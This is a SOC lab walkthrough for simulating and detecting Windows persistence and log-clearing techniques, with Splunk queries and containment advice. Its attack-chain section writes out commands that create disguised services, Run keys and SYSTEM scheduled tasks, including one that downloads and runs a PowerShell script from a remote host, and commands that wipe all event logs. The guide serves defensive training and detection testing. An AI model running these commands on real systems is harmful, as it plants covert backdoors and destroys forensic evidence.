# Simulation 03: Persistence and Defense Evasion

### What You'll Learn

- How persistence techniques (malicious services, registry Run keys, scheduled tasks) work and why attackers need them to survive reboots
- How defense evasion through event log clearing destroys forensic evidence and why it should always trigger a critical alert
- Which Windows Event IDs (7045, 4698, 1102) and Sysmon events (Event 1, 11, 12, 13) reveal persistence installation and log tampering
- How to write SPL queries that identify all persistence mechanisms on a compromised host and build a complete timeline
- How to recommend containment actions like removing persistence, enabling AppLocker/WDAC, and protecting event logs with centralized forwarding

### Why This Matters in the Real World

Persistence is what separates a one-time intrusion from a long-term compromise. If you catch an attacker but miss their persistence mechanisms, they will be back within hours after you remediate. In a real SOC, you will encounter scheduled tasks and new services being created constantly -- most are legitimate software installations, but hiding among them could be an attacker's backdoor. Recognizing the difference between a legitimate SCCM deployment service and a malicious reverse shell service is a core skill for any SOC analyst.

## Objective

Simulate persistence and defense evasion techniques that attackers use to maintain access and avoid detection after initial compromise. Validate that SIEM rules detect service creation, registry modification, scheduled tasks, and log clearing.

## MITRE ATT&CK Mapping

| Technique ID | Technique Name | Tactic |
|---|---|---|
| T1543.003 | Create or Modify System Process: Windows Service | Persistence |
| T1547.001 | Boot or Logon Autostart Execution: Registry Run Keys | Persistence |
| T1053.005 | Scheduled Task/Job: Scheduled Task | Persistence / Execution |
| T1070.001 | Indicator Removal: Clear Windows Event Logs | Defense Evasion |

## Prerequisites

### Lab Environment

- **Target Host**: Windows 10/11 workstation (`WIN10-PC01`) with local admin access
- **Domain Controller**: Windows Server 2019/2022 (`DC01`)
- **Splunk**: Universal Forwarder + Sysmon on target host
- **Access Level**: Local administrator (simulating post-exploitation)

### Tools Required

- [Atomic Red Team](https://github.com/redcanaryco/invoke-atomicredteam) (primary)
- Built-in Windows tools (sc.exe, reg.exe, schtasks.exe, wevtutil.exe)

### Pre-Simulation Checklist

- [ ] Sysmon Events 1 (ProcessCreate), 12/13/14 (RegistryEvent), 11 (FileCreate) enabled
- [ ] Windows Security Events 4698 (Scheduled Task Created), 4720 (Account Created) enabled
- [ ] Windows System Event 7045 (Service Installed) captured
- [ ] Windows Security Event 1102 (Audit Log Cleared) enabled
- [ ] Detection rules for persistence mechanisms are enabled
- [ ] Baseline current persistence dashboard state

---

## Attack Chain

### Phase 1: Malicious Service Creation (T1543.003)

Attackers create Windows services to run malicious payloads at system startup. Services run with SYSTEM privileges by default, making this a combined persistence and privilege escalation technique.

#### Step 1A: Atomic Red Team Tests

```powershell
# T1543.003 Test #1 — Modify Fax service to launch payload
Invoke-AtomicTest T1543.003 -TestNumbers 1

# T1543.003 Test #2 — Create service using sc.exe
Invoke-AtomicTest T1543.003 -TestNumbers 2
```

#### Step 1B: Manual Service Creation

```cmd
# Create a service that executes a reverse shell (simulated with calc.exe)
sc create TestPersistSvc binPath= "cmd.exe /c C:\Windows\Temp\payload.exe" start= auto DisplayName= "Windows Test Service"
sc description TestPersistSvc "Provides essential Windows testing functionality"

# Create a service with PowerShell payload
sc create UpdateHealthSvc binPath= "cmd.exe /c powershell.exe -WindowStyle Hidden -Command \"IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/beacon.ps1')\"" start= auto

# Start the service to trigger
sc start TestPersistSvc
```

**What to observe:**

| Event | Source | What Happens |
|---|---|---|
| System Event 7045 | Target | New service installed with binary path |
| Sysmon Event 1 | Target | `sc.exe` process creation with `create` arguments |
| Sysmon Event 13 | Target | Registry modification under `HKLM\SYSTEM\CurrentControlSet\Services` |

### Phase 2: Registry Run Key Persistence (T1547.001)

Registry Run keys execute programs whenever a user logs in. Attackers add entries to these keys to ensure their malware survives reboots.

#### Step 2A: Atomic Red Team Tests

```powershell
# T1547.001 Test #1 — Reg Key Run - HKLM
Invoke-AtomicTest T1547.001 -TestNumbers 1

# T1547.001 Test #2 — Reg Key Run - HKCU
Invoke-AtomicTest T1547.001 -TestNumbers 2

# T1547.001 Test #5 — PowerShell Registry RunOnce
Invoke-AtomicTest T1547.001 -TestNumbers 5
```

#### Step 2B: Manual Registry Modification

```cmd
# Add HKLM Run key (machine-level persistence, requires admin)
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v WindowsUpdate /t REG_SZ /d "C:\Windows\Temp\updater.exe" /f

# Add HKCU Run key (user-level persistence)
reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v OneDriveSync /t REG_SZ /d "powershell.exe -WindowStyle Hidden -File C:\Users\Public\sync.ps1" /f

# Add RunOnce key (executes once on next logon, then deletes itself)
reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce" /v SystemCheck /t REG_SZ /d "cmd.exe /c C:\Windows\Temp\check.bat" /f
```

**What to observe:**

| Event | Source | What Happens |
|---|---|---|
| Sysmon Event 13 | Target | `SetValue` on Run/RunOnce registry keys |
| Sysmon Event 1 | Target | `reg.exe` process creation with Run key paths |
| Sysmon Event 12 | Target | Registry key creation event |

### Phase 3: Scheduled Task Persistence (T1053.005)

Scheduled tasks allow code execution at specified times or events. Attackers use them for persistence and to execute payloads during off-hours when SOC coverage may be reduced.

#### Step 3A: Atomic Red Team Tests

```powershell
# T1053.005 Test #1 — Scheduled Task Startup Script
Invoke-AtomicTest T1053.005 -TestNumbers 1

# T1053.005 Test #2 — Scheduled Task (cmd.exe)
Invoke-AtomicTest T1053.005 -TestNumbers 2
```

#### Step 3B: Manual Scheduled Task Creation

```cmd
# Create task that runs at logon
schtasks /create /tn "MicrosoftEdgeUpdate" /tr "powershell.exe -WindowStyle Hidden -File C:\Users\Public\update.ps1" /sc ONLOGON /ru SYSTEM /f

# Create task that runs every 15 minutes
schtasks /create /tn "\Microsoft\Windows\Maintenance\SystemCleanup" /tr "cmd.exe /c C:\Windows\Temp\cleanup.bat" /sc MINUTE /mo 15 /ru SYSTEM /f

# Create task that runs at a specific time
schtasks /create /tn "SecurityScan" /tr "C:\Windows\Temp\scanner.exe" /sc DAILY /st 02:00 /ru SYSTEM /f
```

**What to observe:**

| Event | Source | What Happens |
|---|---|---|
| Sysmon Event 1 | Target | `schtasks.exe` process with `/create` arguments |
| Security Event 4698 | Target | Scheduled task registration with XML details |
| Sysmon Event 11 | Target | Task XML file created in `C:\Windows\System32\Tasks\` |

### Phase 4: Event Log Clearing (T1070.001)

After establishing persistence, attackers clear event logs to destroy evidence of their activity. This is a critical defense evasion technique and should always trigger a high-severity alert.

#### Step 4A: Atomic Red Team Tests

```powershell
# T1070.001 Test #1 — Clear Logs
Invoke-AtomicTest T1070.001 -TestNumbers 1

# T1070.001 Test #2 — Clear Event Logs via PowerShell
Invoke-AtomicTest T1070.001 -TestNumbers 2
```

#### Step 4B: Manual Log Clearing

```cmd
# Clear Security log
wevtutil cl Security

# Clear System log
wevtutil cl System

# Clear Sysmon log
wevtutil cl "Microsoft-Windows-Sysmon/Operational"

# Clear all logs via PowerShell
Get-WinEvent -ListLog * | ForEach-Object { [System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($_.LogName) }
```

**What to observe:**

| Event | Source | What Happens |
|---|---|---|
| Sysmon Event 1 | Target | `wevtutil.exe` with `cl` arguments |
| Security Event 1102 | Target | Audit log was cleared (this event persists even after clearing) |
| System Event 104 | Target | System log was cleared |

> **Important**: Event 1102 is generated *after* the Security log is cleared, so it will always appear even if the attacker clears the log. This is by design and is a critical detection opportunity.

### Cleanup

```powershell
# Clean up Atomic Red Team artifacts
Invoke-AtomicTest T1543.003 -TestNumbers 1,2 -Cleanup
Invoke-AtomicTest T1547.001 -TestNumbers 1,2,5 -Cleanup
Invoke-AtomicTest T1053.005 -TestNumbers 1,2 -Cleanup

# Manual cleanup
sc delete TestPersistSvc
sc delete UpdateHealthSvc
reg delete "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v WindowsUpdate /f
reg delete "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v OneDriveSync /f
reg delete "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce" /v SystemCheck /f
schtasks /delete /tn "MicrosoftEdgeUpdate" /f
schtasks /delete /tn "\Microsoft\Windows\Maintenance\SystemCleanup" /f
schtasks /delete /tn "SecurityScan" /f
```

---

## Expected Detections

### Detection Rules That Should Fire

| Rule | Technique | Severity | Log Source |
|---|---|---|---|
| New Service Created with Suspicious Binary Path | T1543.003 | High | System Event 7045 |
| Service Created via sc.exe | T1543.003 | Medium | Sysmon Event 1 |
| Registry Run Key Modification | T1547.001 | High | Sysmon Event 13 |
| Registry Run Key Set via reg.exe | T1547.001 | Medium | Sysmon Event 1 |
| Scheduled Task Created via schtasks.exe | T1053.005 | Medium | Sysmon Event 1 |
| Scheduled Task Registration | T1053.005 | Medium | Security Event 4698 |
| Windows Event Log Cleared | T1070.001 | Critical | Security Event 1102 |
| Wevtutil Log Clearing | T1070.001 | High | Sysmon Event 1 |

### Dashboard Panels That Should Show Activity

| Dashboard | Panel | What to Look For |
|---|---|---|
| Persistence Mechanisms | New Services Created | TestPersistSvc, UpdateHealthSvc with suspicious paths |
| Persistence Mechanisms | Registry Run Key Changes | New entries in Run/RunOnce keys with suspicious values |
| Persistence Mechanisms | Scheduled Tasks Created | Tasks with PowerShell/cmd.exe actions |
| Endpoint Process Activity | Suspicious Process Creations - LOLBins | sc.exe, reg.exe, schtasks.exe, wevtutil.exe |
| Alert Summary | Recent Critical Alerts | Event log clearing alert (highest priority) |
| Alert Summary | Alert Trend Over Time | Spike in alerts during simulation window |

---

## Investigation Workflow

### Step 1: Identify All Persistence Mechanisms on a Host

```spl
(index=sysmon OR index=wineventlog) (Computer="WIN10-PC01" OR ComputerName="WIN10-PC01")
| eval persistence_type=case(
    EventCode=7045, "Service Created: ".ServiceName." | Path: ".ImagePath,
    EventCode=13 AND match(TargetObject, "(?i)\\\\Run"), "Registry Run Key: ".TargetObject." | Value: ".Details,
    EventCode=4698, "Scheduled Task: ".TaskName,
    EventCode=1 AND match(Image, "(?i)schtasks") AND match(CommandLine, "(?i)create"), "Task via schtasks: ".CommandLine,
    EventCode=1 AND match(Image, "(?i)sc\.exe") AND match(CommandLine, "(?i)create"), "Service via sc.exe: ".CommandLine,
    1=1, null()
    )
| where isnotnull(persistence_type)
| table _time, persistence_type, User
| sort _time
```

### Step 2: Check for Defense Evasion

```spl
(index=wineventlog EventCode=1102) OR (index=sysmon EventCode=1 Image="*\\wevtutil.exe")
| eval evasion_type=case(
    EventCode=1102, "AUDIT LOG CLEARED by ".SubjectUserName,
    EventCode=1, "Log clearing command: ".CommandLine
    )
| table _time, Computer, evasion_type
| sort _time
```

### Step 3: Timeline the Full Persistence Chain

```spl
(index=sysmon OR index=wineventlog) (Computer="WIN10-PC01" OR ComputerName="WIN10-PC01")
    EventCode IN (1, 7045, 13, 4698, 1102)
| eval action=case(
    EventCode=7045, "SERVICE: ".ServiceName,
    EventCode=13, "REGISTRY: ".TargetObject,
    EventCode=4698, "SCHED_TASK: ".TaskName,
    EventCode=1102, "LOG_CLEARED",
    EventCode=1, "PROCESS: ".Image,
    1=1, "EVENT: ".EventCode
    )
| table _time, EventCode, action, User
| sort _time
```

### Step 4: Check if Persistence Survived Reboot

```spl
index=sysmon EventCode=1 Computer="WIN10-PC01"
| where match(Image, "(?i)(updater\.exe|sync\.ps1|cleanup\.bat|scanner\.exe|payload\.exe)")
    OR match(CommandLine, "(?i)(updater\.exe|sync\.ps1|cleanup\.bat|scanner\.exe)")
| table _time, User, ParentImage, Image, CommandLine
| sort _time
```

---

## Containment Recommendations

1. **Remove all identified persistence mechanisms** -- delete services, registry keys, and scheduled tasks
2. **Audit the host** for additional persistence not covered in this simulation (WMI subscriptions, DLL search order hijacking, COM objects)
3. **Collect forensic image** before cleanup if this is a real incident
4. **Check other hosts** the compromised account has access to for the same persistence techniques
5. **Restore event logs** from a backup or central log server if logs were cleared
6. **Implement AppLocker/WDAC** to restrict which binaries can be registered as services
7. **Enable Protected Event Logging** and forward logs to a central SIEM in real-time (attackers cannot clear centrally stored logs)
8. **Restrict scheduled task creation** via Group Policy to authorized accounts only
9. **Monitor registry keys** with Sysmon Event 13 -- ensure detection coverage for all common persistence paths

---

## Success Criteria

- [ ] System Event 7045 captured for all created services with correct binary paths
- [ ] Sysmon Event 13 captured registry Run key modifications with key paths and values
- [ ] Security Event 4698 captured scheduled task creation
- [ ] Security Event 1102 fired when Security log was cleared
- [ ] Persistence Mechanisms dashboard populates all 5 panels with simulation data
- [ ] Alert Summary shows the log clearing event as a critical alert
- [ ] Investigation timeline query produces a chronological view of the full attack chain
- [ ] All cleanup commands execute successfully and persistence is removed
